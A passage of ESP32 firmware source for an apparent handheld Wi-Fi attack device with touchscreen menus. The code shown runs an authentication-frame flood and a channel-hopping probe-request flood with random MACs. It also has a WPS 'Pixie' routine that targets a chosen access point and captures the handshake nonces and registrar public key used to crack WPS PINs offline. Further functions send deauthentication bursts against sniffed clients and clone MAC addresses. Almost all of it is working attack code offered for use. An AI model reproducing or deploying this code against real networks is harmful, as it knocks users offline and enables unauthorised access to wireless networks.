      t.setTextColor(C_MUTED, C_BG);
      t.drawString("CHANNEL", 12, 76, 1);
      t.setTextColor(C_GREEN, C_BG);
      char cb[16];
      snprintf(cb, sizeof(cb), "%u", ch);
      t.drawString(cb, 12, 88, 2);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("AUTH FRAMES", 12, 116, 1);
      t.setTextColor(C_AMBER, C_BG);
      char fb[32];
      snprintf(fb, sizeof(fb), "%lu", (unsigned long)sent);
      t.drawString(fb, 12, 128, 3);
      uint32_t secs = (millis() - start) / 1000;
      t.setTextColor(C_MUTED, C_BG);
      snprintf(fb, sizeof(fb), "%lu/s  %lus", (unsigned long)(sent / (secs ? secs : 1)),
               (unsigned long)secs);
      t.drawString(fb, 12, 160, 1);
      ui.footer("TAP / BOOT = STOP");
    }
    delay(1);
  }
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  (void)last;
  while (digitalRead(0) == LOW) delay(10);
}

void probeLoad(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  carrierAp();
  esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);

  uint32_t sent = 0;
  uint32_t lastDraw = 0;
  uint32_t start = millis();
  uint8_t hop = 6;
  uint32_t hopAt = millis();

  bool stop = false;
  while (digitalRead(0) == HIGH && !stop) {
    if (ui.exitRequested(true)) break;
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      break;
    }
    for (int i = 0; i < 30; i++) {
      if ((i & 7) == 0 && ui.exitRequested(true)) {
        stop = true;
        break;
      }
      if (sendProbeFrame(hop)) sent++;
      if ((i & 7) == 7) yield();
    }
    if (millis() - hopAt > 200) {
      hopAt = millis();
      hop = (hop >= 13) ? 1 : hop + 1;
      esp_wifi_set_channel(hop, WIFI_SECOND_CHAN_NONE);
    }
    if (millis() - lastDraw > 250) {
      lastDraw = millis();
      t.fillScreen(C_BG);
      ui.header("PROBE FLOOD", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("PROBE REQUESTS", 12, 44, 1);
      t.setTextColor(C_AMBER, C_BG);
      char fb[32];
      snprintf(fb, sizeof(fb), "%lu", (unsigned long)sent);
      t.drawString(fb, 12, 56, 3);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("CHANNEL", 12, 100, 1);
      t.setTextColor(C_GREEN, C_BG);
      snprintf(fb, sizeof(fb), "%u", hop);
      t.drawString(fb, 12, 112, 2);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("random MAC + random SSID", 12, 150, 1);
      ui.footer("TAP / BOOT = STOP");
    }
    delay(1);
  }
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  (void)start;
  while (digitalRead(0) == LOW) delay(10);
}

// ---------------------------------------------------------------------------
// WPS Pixie: enrollee handshake capture (M1-M8 + registrar public key)
// ---------------------------------------------------------------------------
namespace {
portMUX_TYPE gPixieMux = portMUX_INITIALIZER_UNLOCKED;

struct PixieData {
  volatile uint32_t frames;
  volatile uint8_t seen;      // bit (msg-1) for M1..M8
  volatile uint8_t lastMsg;
  volatile int pkLen;
  volatile int authLen;
  volatile int enLen;
  volatile int rnLen;
  uint8_t pk[192];
  uint8_t auth[8];
  uint8_t en[16];
  uint8_t rn[16];
};
PixieData gPixie;

IRAM_ATTR void pixieTake(uint16_t id, const uint8_t *val, int len) {
  if (id == 0x103C && len > 0) {                 // registrar public key
    int c = len > 192 ? 192 : len;
    memcpy(gPixie.pk, val, c);
    gPixie.pkLen = c;
  } else if (id == 0x1005 && len > 0) {          // auth type
    int c = len > 8 ? 8 : len;
    memcpy(gPixie.auth, val, c);
    gPixie.authLen = c;
  } else if (id == 0x101A && len == 16) {        // enrollee nonce
    memcpy(gPixie.en, val, 16);
    gPixie.enLen = 16;
  } else if (id == 0x101B && len == 16) {        // registrar nonce
    memcpy(gPixie.rn, val, 16);
    gPixie.rnLen = 16;
  }
}

void IRAM_ATTR pixieCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 36) return;
  if ((f[0] & 0x0C) != 0x08) return;             // data
  int hdr = 24;
  if (f[0] & 0x80) hdr += 2;                     // QoS
  if (len < hdr + 20) return;
  const uint8_t *llc = f + hdr;
  if (llc[0] != 0xAA || llc[1] != 0xAA || llc[6] != 0x88 || llc[7] != 0x8E)
    return;
  const uint8_t *eap = llc + 8;
  if (eap[1] != 0) return;                       // EAPOL type 0: EAP packet
  const uint8_t *wsc = eap + 4;                  // EAP header
  if (wsc[4] != 0xFE || wsc[5] != 0x00 || wsc[6] != 0x37 || wsc[7] != 0x2A)
    return;                                      // EAP expanded WSC vendor id
  const uint8_t *tlv = wsc + 12;
  int end = hdr + 8 + 4 + (int)((eap[2] << 8) | eap[3]);
  if (end > len) end = len;

  portENTER_CRITICAL_ISR(&gPixieMux);
  gPixie.frames++;
  int pos = (int)(tlv - f);
  uint8_t msg = 0;
  while (pos + 4 <= end) {
    uint16_t id = ((uint16_t)f[pos] << 8) | f[pos + 1];
    int alen = ((int)f[pos + 2] << 8) | f[pos + 3];
    const uint8_t *val = f + pos + 4;
    if (pos + 4 + alen > end) break;
    if (id == 0x1022 && alen >= 1) msg = val[0];
    else pixieTake((uint16_t)id, val, alen);
    pos += 4 + alen;
  }
  if (msg >= 4 && msg <= 11) {
    gPixie.seen |= (1u << (msg - 4));
    gPixie.lastMsg = msg;
  }
  portEXIT_CRITICAL_ISR(&gPixieMux);
}
}  // namespace

void wpsPixie(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  // Reuse the WPS scan collector.
  portENTER_CRITICAL(&gWpsMux);
  gWpsFound = 0;
  memset(gWps, 0, sizeof(gWps));
  portEXIT_CRITICAL(&gWpsMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(120);

  t.fillScreen(C_BG);
  ui.header("WPS CAPTURE", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("scanning for WPS...", 12, 48, 1);

  wifi_promiscuous_filter_t flt;
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsSniffer);
  esp_wifi_set_promiscuous(true);
  uint32_t start = millis();
  bool scanCancelled = false;
  while (millis() - start < 9000) {
    if (digitalRead(0) == LOW) {
      scanCancelled = true;
      break;
    }
    if (ui.exitRequested(true)) {
      scanCancelled = true;
      break;
    }
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      scanCancelled = true;
      break;
    }
    int ch = 1 + ((millis() - start) / 500) % 13;
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    delay(40);
  }
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  while (digitalRead(0) == LOW) delay(10);
  if (scanCancelled) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  WpsAp results[24];
  int count;
  portENTER_CRITICAL(&gWpsMux);
  count = gWpsFound;
  memcpy(results, gWps, sizeof(WpsAp) * count);
  portEXIT_CRITICAL(&gWpsMux);

  if (count == 0) {
    t.fillScreen(C_BG);
    ui.header("WPS CAPTURE", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("No WPS APs found.", 12, 60, 2);
    ui.footer("BOOT = BACK");
    int x, y;
    ui.waitTap(x, y, true);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  const char *labels[24];
  int pick[24];
  int named = 0;
  for (int i = 0; i < count; i++) {
    if (!results[i].ssid[0]) continue;
    labels[named] = results[i].ssid;
    pick[named] = i;
    named++;
  }
  if (named == 0) {
    t.fillScreen(C_BG);
    ui.header("WPS CAPTURE", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("No named WPS APs.", 12, 60, 2);
    ui.footer("BOOT = BACK");
    int x, y;
    ui.waitTap(x, y, true);
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }
  int sel = ui.menu("PIXIE TARGET", labels, named, true);
  if (sel < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  int choice = pick[sel];
  uint8_t ch = results[choice].ch;
  String ssid = labels[sel];
  uint8_t bssid[6];
  memcpy(bssid, results[choice].bssid, 6);

  portENTER_CRITICAL(&gPixieMux);
  memset(&gPixie, 0, sizeof(gPixie));
  portEXIT_CRITICAL(&gPixieMux);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

  esp_wps_config_t cfg = WPS_CONFIG_INIT_DEFAULT(WPS_TYPE_PIN);
  bool wpsOk = (esp_wifi_wps_enable(&cfg) == ESP_OK);
  esp_err_t st = wpsOk ? esp_wifi_wps_start(0) : ESP_FAIL;
  if (!wpsOk || st != ESP_OK) {
    if (wpsOk) esp_wifi_wps_disable();
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    t.fillScreen(C_BG);
    ui.header("WPS CAPTURE", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("WPS start failed.", 12, 60, 2);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("tap or BOOT to return", 12, 90, 1);
    ui.footer("TAP / BOOT = BACK");
    int fx, fy;
    ui.waitTap(fx, fy, true);
    ui.waitRelease(400);
    return;
  }

  delay(60);
  wifi_promiscuous_filter_t df;
  df.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&df);
  esp_wifi_set_promiscuous_rx_cb(pixieCb);
  esp_wifi_set_promiscuous(true);

  uint32_t began = millis();
  uint32_t lastDraw = 0;
  while (digitalRead(0) == HIGH) {
    if (ui.exitRequested(true)) break;
    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      break;
    }
    if (millis() - began > 60000) break;

    if (millis() - lastDraw > 350) {
      lastDraw = millis();
      uint32_t frames;
      uint8_t seen, lastMsg;
      int pkLen;
      uint8_t pk[16];
      portENTER_CRITICAL(&gPixieMux);
      frames = gPixie.frames;
      seen = gPixie.seen;
      lastMsg = gPixie.lastMsg;
      pkLen = gPixie.pkLen;
      memcpy(pk, gPixie.pk, 16);
      portEXIT_CRITICAL(&gPixieMux);

      t.fillScreen(C_BG);
      ui.header("WPS CAPTURE", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      char sb[40];
      ui.textFit(ssid.c_str(), sb, sizeof(sb), W - 24, 2);
      t.setTextColor(C_TEXT, C_BG);
      t.drawString(sb, 12, 38, 2);
      t.setTextColor(C_MUTED, C_BG);
      char lb[40];
      snprintf(lb, sizeof(lb), "ch%u  %lums", ch, (unsigned long)(millis() - began));
      t.drawString(lb, 12, 62, 1);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("EAPOL", 12, 84, 1);
      t.setTextColor(C_GREEN, C_BG);
      snprintf(lb, sizeof(lb), "%lu frames", (unsigned long)frames);
      t.drawString(lb, 12, 96, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("MESSAGES", 12, 124, 1);
      char ms[24];
      int p = 0;
      for (int m = 0; m < 8; m++) {
        if (seen & (1u << m)) ms[p++] = '1' + m;
        else ms[p++] = '-';
      }
      ms[p] = 0;
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(ms, 12, 136, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("REGISTRAR PUBKEY", 12, 164, 1);
      char hex[40] = "";
      if (pkLen > 0) {
        for (int i = 0; i < 8; i++) {
          char b[4];
          snprintf(b, sizeof(b), "%02X", pk[i]);
          strcat(hex, b);
        }
        strcat(hex, "..");
      } else {
        strcpy(hex, "waiting for M2");
      }
      t.setTextColor(C_GREEN, C_BG);
      t.drawString(hex, 12, 176, 1);

      ui.footer(st == ESP_OK ? "TAP / BOOT = STOP" : "WPS START FAILED");
    }
    delay(4);
  }

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  if (wpsOk) esp_wifi_wps_disable();
  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  while (digitalRead(0) == LOW) delay(10);
}


// Sniffer bridge used by the phone dashboard.
void sniffStart(const uint8_t *ap, uint8_t ch) {
  startClientSniff(ap != nullptr, ap, ch);
}

void sniffStop() { stopClientSniff(); }

int sniffCopy(ClientRef *out, int max) {
  if (!out || max <= 0) return 0;
  ClientInfo tmp[80];
  int n = copyClients(tmp, 80);
  if (n > max) n = max;
  for (int i = 0; i < n; i++) {
    memcpy(out[i].mac, tmp[i].mac, 6);
    memcpy(out[i].ap, tmp[i].ap, 6);
    out[i].ch = tmp[i].ch;
  }
  return n;
}

void sendDeauth(const ClientRef &c) {
  static uint16_t seq;
  uint16_t s = seq++;
  sendDeauthBurst(c.mac, c.ap, c.ch, s);
}

void sniffSetCloneMac(const uint8_t *mac) {
  if (mac) memcpy(gCloneMac, mac, 6);
}

bool sniffAssocPending() {
  bool pending = gAssocPending;
  gAssocPending = false;
  return pending;
}

}  // namespace wifi_tests
